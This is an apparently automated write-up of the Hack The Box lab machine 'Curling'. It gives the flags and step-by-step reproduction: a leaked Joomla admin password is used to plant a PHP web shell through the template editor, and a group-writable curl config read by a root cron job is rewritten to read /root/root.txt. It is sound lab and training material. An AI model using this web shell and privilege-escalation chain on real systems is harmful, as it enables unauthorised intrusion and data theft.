# Curling (HTB machine 160)

- **Difficulty** 43 (Easy), Linux
- **Started** 2026-11-27T09:45:22Z, IP `10.129.138.93`
- **ArTeX task** 119
- **User flag** `0c690a5de67a2912319114c5211da198` — accepted
- **Root flag** `d9e7979fb1eedfc2cf8d2c2fc101db04` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 106 blobs referencing `10.129.138.93`.
- ArTeX task `119`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Joomla admin credentials exposed in /secret.txt leading to template-edit RCE (www-data shell) (finding #235, `information_disclosure / remote code execution`)
  - **high** — Root cron runs curl -K on floris-writable admin-area/input allowing root file read (root.txt) (finding #236, `privilege escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.93, TCP/80 (Apache/2.4.29 (Ubuntu)), Joomla 3.8 (per /README.txt and /administrator/manifests/files/joomla.xml). (finding #235)
- Exposed file: GET /secret.txt (17-byte static text, last modified 2018-05-22). (finding #235)
- Admin surface: /administrator/index.php (login form with CSRF token) and option=com_templates template editor. (finding #235)
- Template/parameter: view=template&id=503&file=... (beez3), tasks template.createFile (params name, type) and template.apply (param jform[source]). (finding #235)
- Writable code location: /templates/beez3/ (created /templates/beez3/shell.php). (finding #235)
- Credential affected: Joomla super user floris / <password omitted>. (finding #235)
- Asset: 10.129.138.93 (HTB "Curling", Linux, Joomla 3.8 on port 80, SSH on 22). (finding #236)
- Vulnerable component: root-context scheduled curl -K job consuming /home/floris/admin-area/input. (finding #236)
- Exposed objects: /home/floris/admin-area/input (0660 root:floris, group-writable) and the resulting /home/floris/admin-area/report (0660 root:floris). (finding #236)
- Preconditions: any principal in group floris (here the floris account, reached via the leaked Joomla super-user credential floris:<redacted> → template RCE as www-data → decompression-chain password for floris, documented in finding #235). (finding #236)
- Note on the scheduler entry itself: /etc/cron.d and /etc/crontab were readable by floris and contained no entry referencing admin-area (grep -r curling /etc/cron* → empty); the root crontab in /var/spool/cron/crontabs/root is not readable by non-root. The root context of the job is therefore inferred from behaviour: admin-area/report is root-owned and was regenerated from input every minute, and responded to a root-only file:// URL. (finding #236)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #235 (high, `information_disclosure / remote code execution`) — Joomla admin credentials exposed in /secret.txt leading to template-edit RCE (www-data shell)**
- **Enumeration / affected scope:** (1) Asset: 10.129.138.93, TCP/80 (Apache/2.4.29 (Ubuntu)), Joomla 3.8 (per /README.txt and /administrator/manifests/files/joomla.xml). (2) Exposed file: GET /secret.txt (17-byte static text, last modified 2018-05-22). (3) Admin surface: /administrator/index.php (login form with CSRF token) and option=com_templates template editor. (4) Template/parameter: view=template&id=503&file=... (beez3), tasks template.createFile (params name, type) and template.apply (param jform[source]). (5) Writable code location: /templates/beez3/ (created /templates/beez3/shell.php). (6) Credential affected: Joomla super user floris / <password omitted>.
- **Attack path:** http://10.129.138.93/secret.txt is served from the Joomla web root and contains <password omitted>, the base64 encoding of the Joomla super-user password <password omitted> (user floris). Using it against /administrator gives full admin access, and the Joomla template editor (com_templates, template id 503 / beez3) allows creating and editing a PHP file inside the web root, yielding unauthenticated-to-RCE command execution as www-data.
- **Key reproduction steps:** (1) Fetch the exposed secret and decode it: curl -s -i --noproxy '*' http://10.129.138.93/secret.txt # -> 200, body: <password omitted> echo <password omitted> | base64 -d # -> <password omitted> (2) Fetch the admin login page, grab the 32-hex CSRF token (<input type="hidden" name="<32hex>" value="1" />), and POST the credentials: POST /administrator/index.php username=floris&passwd=<redacted> # -> 200, response contains "logout" => authenticated (3) List templates and note ...view=template&id=503&file=aG9tZQ== (beez3). GET that editor page to obtain a second CSRF token. (4) Create a PHP file in the template via the file-manager task (file is base64 of the current directory index.php, name/type define the new file): POST /administrator/index.php?option=com_templates&task=template.createFile&id=503&file=aW5kZXgucGhw name=shell&type=php&address=&<token>=1 # -> 303 Location: ...view=template&id=503&file=L3NoZWxsLnBocA%3D%3D (/shell.php created) (5) GET the editor page for file=L3NoZWxsLnBocA%3D%3D, then save the PHP source: POST /administrator/index.php?option=com_templates&view=template&id=503&file=L3NoZWxsLnBocA%3D%3D jform[extension_id]=503&jform[filename]=/shell.php jform[source]=<?php if(isset($_GET['c'])){ echo "---"; system($_GET['c']); echo "---"; } ?> task=template.apply&<token>=1 # -> 303 (6) Execute commands: curl -s --noproxy '*' "http://10.129.138.93/templates/beez3/shell.php?c=id;hostname;whoami" # ---uid=33(www-data) gid=33(www-data) groups=33(www-data) # curling # www-data # ---
- **Outcome / measured impact:** All measurements were executed live against the target on 2026-11-27 (proof basis: executed-live): 1 unauthenticated GET /secret.txt → HTTP 200, Content-Length: 17, body <password omitted> → decodes to <password omitted> (1 of 1 disclosure requests succeeded; /robots.txt was 404, so the credential came from this exposed path only). 1 POST /administrator/index.php login with floris:<redacted> → HTTP 200 and the string logout present in the response → authenticated as a super user (1 of 1 login attempts succeeded). 1 template.createFile request → HTTP 303 to ...&file=L3NoZWxsLnBocA%3D%3D (i.e. /shell.php created) and 1 template.apply request → HTTP 303 (1 of 1 template write succeeded). 1 GET /templates/beez3/shell.php?c=id;hostname;whoami → returned uid=33(www-data) gid=33(www-data) groups=33(www-data), curling, www-data → arbitrary command execution confirmed (1 of 1 commands executed; output returned verbatim). Net: a complete unauthenticated → admin → www-data RCE chain in 5 HTTP requests, no failed attempts, no defense (WAF, rate limit, extension filter) observed.

**Finding #236 (high, `privilege escalation`) — Root cron runs curl -K on floris-writable admin-area/input allowing root file read (root.txt)**
- **Enumeration / affected scope:** (1) Asset: 10.129.138.93 (HTB "Curling", Linux, Joomla 3.8 on port 80, SSH on 22). (2) Vulnerable component: root-context scheduled curl -K job consuming /home/floris/admin-area/input. (3) Exposed objects: /home/floris/admin-area/input (0660 root:floris, group-writable) and the resulting /home/floris/admin-area/report (0660 root:floris). (4) Preconditions: any principal in group floris (here the floris account, reached via the leaked Joomla super-user credential floris:<redacted> → template RCE as www-data → decompression-chain password for floris, documented in finding #235). (5) Note on the scheduler entry itself: /etc/cron.d and /etc/crontab were readable by floris and contained no entry referencing admin-area (grep -r curling /etc/cron* → empty); the root crontab in /var/spool/cron/crontabs/root is not readable by non-root. The root context of the job is therefore inferred from behaviour: admin-area/report is root-owned and was regenerated from input every minute, and responded to a root-only file:// URL.
- **Attack path:** On the HTB host 10.129.138.93 ("Curling"), a root-context scheduled task executes curl -K /home/floris/admin-area/input — a curl config file that is owned by root but group-writable by the unprivileged user floris (-rw-rw---- 1 root floris). Because curl -K honours the url = directive and accepts the file:// scheme, any member of group floris can point the fetch at a root-only file; root's curl then writes that file's bytes into the co-located admin-area/report, which is also group-readable by floris. This was used to read /root/root.txt verbatim.
- **Key reproduction steps:** (1) Obtain a shell as floris on 10.129.138.93 (see finding #235 for the credential chain). (2) Confirm the setup: ls -la ~/admin-area/ # drwxr-x--- 2 root floris 4096 ... . # -rw-rw---- 1 root floris 30 ... input # -rw-rw---- 1 root floris 14236 ... report cat ~/admin-area/input # url = "http://127.0.0.1" report already holds the Joomla HTML page fetched from http://127.0.0.1, and its mtime advances every minute — evidence a root process is consuming input. (3) Back up the config and point it at a root-only file: cp ~/admin-area/input ~/input.bak printf 'url = "file:///root/root.txt"\n' > ~/admin-area/input (4) Wait for the next scheduler tick (~60 s), then read the output: date; ls -la ~/admin-area/report; head -c 300 ~/admin-area/report # Fri Nov 27 09:50:20 UTC 2026 # -rw-rw---- 1 root floris 33 Nov 27 09:50 admin-area/report # <hex omitted> (5) Restore the original config (cleanliness): cp ~/input.bak ~/admin-area/input # -> url = "http://127.0.0.1" Only files touched on the target: /home/floris/admin-area/input and /home/floris/admin-area/report (plus the attacker's ~/input.bak).
- **Outcome / measured impact:** 1 of 1 payload variants attempted succeeded: rewriting admin-area/input to url = "file:///root/root.txt" caused root's curl to place the target file's contents into admin-area/report on the very next scheduler cycle. Result was a 33-byte root-owned report (mtime 2026-11-27 09:50) containing exactly <hex omitted> — the contents of /root/root.txt. Latency: ~55 s wait (one cron tick); no failures, no counterevidence needed. Defense in place that was bypassed: file mode 0660 root:floris restricts the file to group floris (www-data cannot write it), but floris is in that group, and the consuming process runs as root. Proof basis: executed live against the target over SSH (paramiko).

### Privilege escalation

- **Finding #235 (high) — Joomla admin credentials exposed in /secret.txt leading to template-edit RCE (www-data shell):** http://10.129.138.93/secret.txt is served from the Joomla web root and contains <password omitted>, the base64 encoding of the Joomla super-user password <password omitted> (user floris). Using it against /administrator gives full admin access, and the Joomla template editor (com_templates, template id 503 / beez3) allows creating and editing a PHP file inside the web root, yielding unauthenticated-to-RCE command execution as www-data.
- **Finding #236 (high) — Root cron runs curl -K on floris-writable admin-area/input allowing root file read (root.txt):** On the HTB host 10.129.138.93 ("Curling"), a root-context scheduled task executes curl -K /home/floris/admin-area/input — a curl config file that is owned by root but group-writable by the unprivileged user floris (-rw-rw---- 1 root floris). Because curl -K honours the url = directive and accepts the file:// scheme, any member of group floris can point the fetch at a root-only file; root's curl then writes that file's bytes into the co-located admin-area/report, which is also group-readable by floris. This was used to read /root/root.txt verbatim.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 160).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=119` has status `done`, completed `2026-11-27T09:57:30.133566+00:00`.
- Findings recorded for this task: 2 (finding IDs #235, #236).

### Source references

- Queue entry: `notes/queue.json` (id 160, slug `curling-160`, state `solved`, retired `true`).
- Task record: `data/tasks/119/` (18 files; task name `HTB Curling (10.129.138.93)`).
- Local ARTEX task DB findings: #235, #236.
- Captured transcripts: `data/transcripts/conv-236.jsonl`, `data/transcripts/conv-237.jsonl`, `data/transcripts/exp119-planner.jsonl`, `data/transcripts/exp119-worker-i1539.jsonl`, `data/transcripts/exp119-worker-i1545.jsonl`, `data/transcripts/exp119-worker-i1548.jsonl`, `data/transcripts/exp119-worker-i1550.jsonl`, `data/transcripts/exp119-worker-i1552.jsonl`, `data/transcripts/exp119-worker-i1554.jsonl`, `data/transcripts/exp119-worker-i1555.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 106 blobs referencing `10.129.138.93`.
- Historical ARTEX run log: `.work/logs/box-160.log` (main checkout).
